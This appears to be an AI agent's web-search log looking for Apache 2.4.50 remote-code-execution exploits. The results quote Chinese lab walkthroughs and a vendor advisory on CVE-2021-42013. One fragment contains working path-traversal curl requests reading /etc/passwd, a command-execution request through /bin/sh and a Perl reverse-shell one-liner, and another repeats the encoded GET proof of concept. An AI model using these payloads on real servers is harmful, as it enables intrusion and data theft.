# Tool Call Report: web_search

## Basic Info

- **Tool**: web_search
- **Task**: 1-7
- **Call ID**: 3ETaNqh2O8rzvh7BJuGpIrR8tsd

## Parameters

Parameter generation took **3.40s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "web_search",
  "params": {
    "query": "Apache 2.4.50 vulnerabilities CVE excluding CVE-2021-41773 CVE-2021-42013 GET request RCE exploit",
    "max_results": 15,
    "max_refined_size": 15360
  }
}
``````````

### Parsed Parameters (YAML)

``````````yaml
max_refined_size: 15360
max_results: 15
query: Apache 2.4.50 vulnerabilities CVE excluding CVE-2021-41773 CVE-2021-42013 GET request RCE exploit
``````````

## Execution Result

(empty)

## STDOUT

``````````
## Web Search: Apache 2.4.50 vulnerabilities CVE excluding CVE-2021-41773 CVE-2021-42013 GET request RCE exploit

Search completed, found **6** results.

## Search Result Snippets (6 results)

1. **从一道CTF题看Apache CVE-2021-42013漏洞的实战利用(附Python脚本)**
   URL: https://blog.csdn.net/weixin_42525637/article/details/160678926

2. **CVE-2021-41773 && CVE-2021-42013 经典路径穿越**
   URL: https://blog.csdn.net/renielnxy/article/details/159165977

3. **CVE-2021-42013 Apache HTTP Server 路径穿越漏洞urlutil_文章**
   URL: https://www.sohu.com/a/526946519_99907709

4. **Apache(2.4.49 2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773)**
   URL: https://www.shuzhiduo.com/A/1O5EL4grJ7/

5. **CVE-2021-42013 Apache HTTPd 2.4.49 2.4.50 路径穿越以及RCE漏洞**
   URL: https://developer.aliyun.com/article/1114051

6. **【安全通告】Apache HTTP Server路径穿越及远程代码执行漏洞风险通告(CVE-2021-41773、CVE-2021-42013)**
   URL: https://cloud.tencent.com/announce/detail/1591


Fetching page content from **6** URLs (concurrency=5, timeout=10s)...

Page fetching complete: **4** succeeded, **2** failed/empty.
Starting AI content refinement...

AI refinement complete. Extracted **3** relevant fragments from 1 chunks.

# Web Search Results for: Apache 2.4.50 vulnerabilities CVE excluding CVE-2021-41773 CVE-2021-42013 GET request RCE exploit

## Distilled Content (3 fragments from 6 search results)

### Fragment 1 (Score: 0.95, Lines 9-13)

=== [4] Apache(2.4.49 2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773) ===
URL: https://www.shuzhiduo.com/A/1O5EL4grJ7/
Content:
[Page: Apache(2.4.49  2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&amp;&amp;(CVE-2021-41773)]
Apache(2.4.49  2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773) 首页 Python Java IOS Andorid NodeJS JavaScript HTML5 Apache(2.4.49  2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773) 了了青山见 2025-10-07 17:20:01 原文 Apache(2.4.49  2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773) 复现环境 采用Vulfocus靶场环境进行复现，搭建操作和文章参考具体搭建教程参考 vulfocus不能同步的解决方法/vulfocus同步失败 漏洞简介 Apache HTTP Server是美国阿帕奇（Apache）基金会的一款开源网页服务器。该服务器具有快速、可靠且可通过简单的API进行扩充的特点，发现 Apache HTTP Server 2.4.50 中针对 CVE-2021-41773 的修复不够充分。攻击者可以使用路径遍历攻击将 URL 映射到由类似别名的指令配置的目录之外的文件。如果这些目录之外的文件不受通常的默认配置“要求全部拒绝”的保护，则这些请求可能会成功。如果还为这些别名路径启用了 CGI 脚本，则这可能允许远程代码执行。此问题仅影响 Apache 2.4.49 和 Apache 2.4.50，而不影响更早版本 影响范围 Apache 2.4.49 和 Apache 2.4.50 漏洞复现 环境启动后，确认Apache版本是否符合，将ip地址填入POC进行漏洞探测即可 文件读取 curl -v --path-as-is ' http://xx.xx.xx.xx/icons/../../../../etc/passwd 使用get方法进行请求也可以，但是需要将2e进行url编码替换 /icons/.%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd 命令执行 同样使用curl命令执行即可 curl --data "echo;id" ' http://xx.xx.xx.xx/cgi-bin/../../../../bin/sh 或者使用POST方法提交，将需要执行的命令放在POST数据部分 请求路径 POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh 反弹shell,使用perl语言生成的反弹shell命令 echo;perl -e 'use Socket;$i="IP地址";$p=端口;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};' 以上内容仅作学习记录，如有错误或瑕疵，欢迎批评指正，感谢阅读。 Apache(2.4.49  2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773)的更多相关文章 文件包含上传漏洞&目录遍历命令执行漏洞 文件上传漏洞: 一句话木马 一句话木马主要由两部分组成:执行函数与 接收被执行代码的变量 执行函数: eval() assert() create_function() array_map() arr ... CentOS6.5下Apache防止目录遍历 原先以为CentOS下的Apache应该是默认关闭目录遍历的... 然后拿自己网站试了一下发现想太多...汗 就去改下Apache的配置 首先Apache的配置文件在 /etc/httpd/conf/ ... Apache Flink目录遍历(CVE-2020-17519) 1.漏洞描述 2021年1月5日,Apache Flink官方发布安全更新,修复了由蚂蚁安全非攻实验室发现提交的2个高危漏洞,漏洞之一就是Apache Flink目录遍历漏洞(CVE-2020-175 ... 初识50个Linux命令 1. [命令]:cat [功能说明]: concatenate files and print on the standard output #连接文件并打印到标准输出,有标准输出的都可以用重定向定向 ... 常用的50条linux 命令 从今天起,咱开始正式学习python了,于是遍整理了50条linux的常用命令. 1 线上查询帮助命令 :man   遇到什么不会的命令可以 man +你想要查询的命令 (需要有网),因为是英文的所以 ... linux 50个常用命令 1.ls命令 ls是list的缩写,常用命令为ls(显示出当前目录列表),ls -l(详细显示当前目录列表),ls -lh(人性化的详细显示当前目录列表),ls -a(显示出当前目录列表,包含隐藏文件 ... 【代码审计】711cms_V1.0.5 目录遍历漏洞分析 0x00 环境准备 711CMS官网: https://www.711cms.com/ 网站源码版本:711CMS 1.0.5 正式版(发布时间:2018-01-20) 程序源码下载:https: ... Linux文件与目录常用命令 目录常用命令: cd:切换目录 pwd:显示当前目录 mkdir:新建一个目录 rmdir:删除一个空的目录 ## cd 命令几种常用方法: cd ~username 切换到用户username的主文 ... 小白日记37：kali渗透测试之Web渗透-手动漏洞挖掘（三）-目录遍历、文件包含 手动漏洞挖掘 漏洞类型 #Directory traversal 目录遍历[本台机器操作系统上文件进行读取] 使用者可以通过浏览器/URL地址或者参数变量内容,可以读取web根目录[默认为:/var/ ... nginx 特定目录禁止php执行 LNMP有一个缺点就是目录权限设置上不如Apache,有时候网站程序存在上传漏洞或类似pathinfo的漏洞从而导致被上传了php木马,而给网站和服务器带来比较大危险. 建议将网站目录的PHP权限去掉 ... 随机推荐 MySQL-class 1.数据库和SQL概念 数据库(Database)是按照数据结构来组织.存储和管理数据的仓库,它的产生距今已有六十多年.随着信息技术和市场的发展,数据库变的无处不在:它在电子商务.银行系统等众多领域都 ... instance norm Enhancingdecisiontreeswithtransferlearningforsentimenta 目录 1. 引言 2. 技术原理及概念 2.1 基本概念解释 2.2 技术原理介绍 2.3 相关技术比较 3. 实现步骤与流程 3.1 准备工作:环境配置与依赖安装 3.2 核心模块实现 3.3 集成 ... 前端学习C语言 - 初级指针 初级指针 本篇主要介绍:指针和变量的关系.指针类型.指针的运算符.空指针和野指针.指针和数组.指针和字符串.const 和指针.以及gdb 调试段错误. 基础概念 指针是一种特殊的变量.存放地址的变量 ... Python与MySQL如何保持长连接 Python与MySQL如何保持长连接 介绍 在python后端开发中,时常会与数据库交互,重复的断开.连接 会大大消耗数据库资源. 所以一般都是定义全局变量,来弥补这个缺陷. 但是 Python 与 ... 「学习笔记」KMP 算法 前置知识 前缀 是指从串首开始到某个位置 \(i\) 结束的一个特殊子串. 真前缀 指除了 \(S\) 本身的 \(S\) 的前缀. 举例来说, 字符串 abcabeda 的所有前缀为 {a, ab, ... CSS border(边框) CSS 边框属性 CSS边框属性允许你指定一个元素边框的样式和颜色. 可以为上下左右每个框 定制不同的样式和颜色. 边框样式 边框样式属性指定要显示什么样的边界. border-style属性用来定义 ... 数据安全没保证？GaussDB(for Redis)为你保驾护航 摘要:GaussDB (for Redis)通过账号管理.权限隔离.高危命令禁删/重命名.安全IP免密登录.实例回收站等企业级特性,保障用户数据库数据和信息安全. 本文分享自华为云社区<数据安全 ... 正确处理 CSV 文件的引号和逗号 CSV(Comma-Separated Values,逗号分割值),就是用纯文本的形式存储表格数据,最大的特点就是方便. 作为开发,我们经常面临导数据的问题,特别是后台系统,产品或者运营的同事常常会提 ... PREDIV与PLLMUL配置应用笔记 下图为CH32V305/307和CH32F205/207时钟树框图,在此,以CH32V307VCT6芯片,外置25MHz晶振为例,简述图中PREDIV与PLLMUL的配置方法,最终实现144MHz系统 ... 热门专题 java跨库查询 存临时表 基于Ubuntu18下k8s安装部署步骤 TSP问题是NPC问题 Transaction failure怎么解决 linux如何将未分配的空间分配给其他卷 tmpfs 运输量最小的费用 python php 处理二进制文件 eclipse shift无法进去类 mysql中modify什么意思 php配置memcache C# button在panel中

### Fragment 2 (Score: 0.95, Lines 20-21)

[Page: CVE-2021-42013 Apache HTTPd 2.4.49 2.4.50 路径穿越以及RCE漏洞-阿里云开发者社区]
CVE-2021-42013 Apache HTTPd 2.4.49 2.4.50 路径穿越以及RCE漏洞-阿里云开发者社区 开发者社区 安全 文章 正文 CVE-2021-42013 Apache HTTPd 2.4.49 2.4.50 路径穿越以及RCE漏洞 2022-12-15 822 版权 版权声明： 本文内容由阿里云实名注册用户自发贡献，版权归原作者所有，阿里云开发者社区不拥有其著作权，亦不承担相应法律责任。具体规则请查看《 阿里云开发者社区用户服务协议 》和 阿里云开发者社区知识产权保护指引 》。如果您发现本社区中有涉嫌抄袭的内容，填写 侵权投诉表单 进行举报，一经查实，本社区将立刻删除涉嫌侵权内容。 简介： 影响版本Apache 2.4.49Apache 2.4.50当前描述发现Apache HTTP Server 2.4.50中对CVE-221-41773的修复不足。攻击者可以使用路径遍历攻击将URL映射到Alias类指令配置的目录之外的文件。如果这些目录之外的文件不受通常默认配置“要求全部拒绝”的保护，这些请求可能会成功。如果还为这些别名路径启用了CGI脚本，这可能允许远程代码执行。此问题仅影响Apache 2.4.49和Apache 2.4.50，而不影响早期版本。环境搭建可以查看我的上一篇文章https://developer.aliyun.com/article/11136 影响版本 Apache 2.4.49 Apache 2.4.50 当前描述 发现Apache HTTP Server 2.4.50中对CVE-221-41773的修复不足。攻击者可以使用路径遍历攻击将URL映射到Alias类指令配置的目录之外的文件。如果这些目录之外的文件不受通常默认配置“要求全部拒绝”的保护，这些请求可能会成功。如果还为这些别名路径启用了CGI脚本，这可能允许远程代码执行。此问题仅影响Apache 2.4.49和Apache 2.4.50，而不影响早期版本。 环境搭建可以查看我的上一篇文章 https://developer.aliyun.com/article/1113693?spm=a2c6h.26396819.creator-center.10.43283e1865liIz 靶机ip：192.168.0.11:8080 漏洞复现 我们在kali中对靶场进行抓包 BurpSuite抓到的包 Poc： GET /icons/.%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd HTTP/1.1 把捕获的数据包发送到repeater 然后将坡村复制到数据包中然后发送 复现完成 郝奕程 目录 热门文章 最新文章

### Fragment 3 (Score: 0.90, Lines 28-29)

[Page: 【安全通告】Apache HTTP Server路径穿越及远程代码执行漏洞风险通告（CVE-2021-41773、CVE-2021-42013）]
【安全通告】Apache HTTP Server路径穿越及远程代码执行漏洞风险通告（CVE-2021-41773、CVE-2021-42013） 腾讯云 最新活动 大模型 产品 解决方案 定价 企业中心 云市场 开发者 客户支持 合作与生态 了解腾讯云 关闭 搜索 腾讯云公告 公告详情 扫码查看公告 【安全通告】Apache HTTP Server路径穿越及远程代码执行漏洞风险通告（CVE-2021-41773、CVE-2021-42013） 尊敬的腾讯云用户，您好！ 腾讯云安全运营中心监测到， Apache 官方发布安全通告，披露了 Apache HTTP Server存在路径穿越 漏洞及远程代码执行漏洞，漏洞编号 CVE-2021-41773 。由于修复不完善，导致新版本2.4.50依旧存在漏洞，新漏洞编号CVE-2021-42013。 为避免您的业务受影响，腾讯云安全建议您及时开展安全自查，如在受影响范围，请您及时进行更新修复，避免被外部攻击者入侵。 漏洞详情 Apache HTTP Server（HTTPd）是Apache软件基金会的一个开放源代码的网页服务器。 Apache HTTP Server 2.4.49版本对路径规范化所做的更改中存在一个路径穿越漏洞，攻击者可利用该漏洞读取到Web目录外的其他文件，如系统配置文件、网站源码等，甚至在特定情况下，攻击者可构造恶意请求执行命令，控制服务器。 由于修复不完善 Apache HTTP Server 2.4.50版本依旧存在该漏洞。 且目前已存在在野利用。 风险等级 漏洞风险 攻击者可利用该漏洞获得敏感信息甚至远程执行代码 影响版本 Apache HTTP Server 2.4.49及 2.4.50 版本 安全版本 Apache HTTP Server >= 2.4.51 Apache HTTP Server 非 2.4.49、 2.4.50 修复建议 升级到 Apache HTTP Server 最新安全版本，或使用 Apache HTTP Server 非 2.4.49、 2.4.50 版可无需升级 【备注】：建议您在升级前做好数据备份工作，避免出现意外 漏洞参考 https://httpd.apache.org/security/vulnerabilities_24.html 2021-10-06


## Search Result Snippets (6 results)

1. **从一道CTF题看Apache CVE-2021-42013漏洞的实战利用(附Python脚本)**
   URL: https://blog.csdn.net/weixin_42525637/article/details/160678926

2. **CVE-2021-41773 && CVE-2021-42013 经典路径穿越**
   URL: https://blog.csdn.net/renielnxy/article/details/159165977

3. **CVE-2021-42013 Apache HTTP Server 路径穿越漏洞urlutil_文章**
   URL: https://www.sohu.com/a/526946519_99907709

4. **Apache(2.4.49 2.4.50)--目录遍历--命令执行--(CVE-2021-42013)&&(CVE-2021-41773)**
   URL: https://www.shuzhiduo.com/A/1O5EL4grJ7/

5. **CVE-2021-42013 Apache HTTPd 2.4.49 2.4.50 路径穿越以及RCE漏洞**
   URL: https://developer.aliyun.com/article/1114051

6. **【安全通告】Apache HTTP Server路径穿越及远程代码执行漏洞风险通告(CVE-2021-41773、CVE-2021-42013)**
   URL: https://cloud.tencent.com/announce/detail/1591


``````````

## STDERR

(empty)
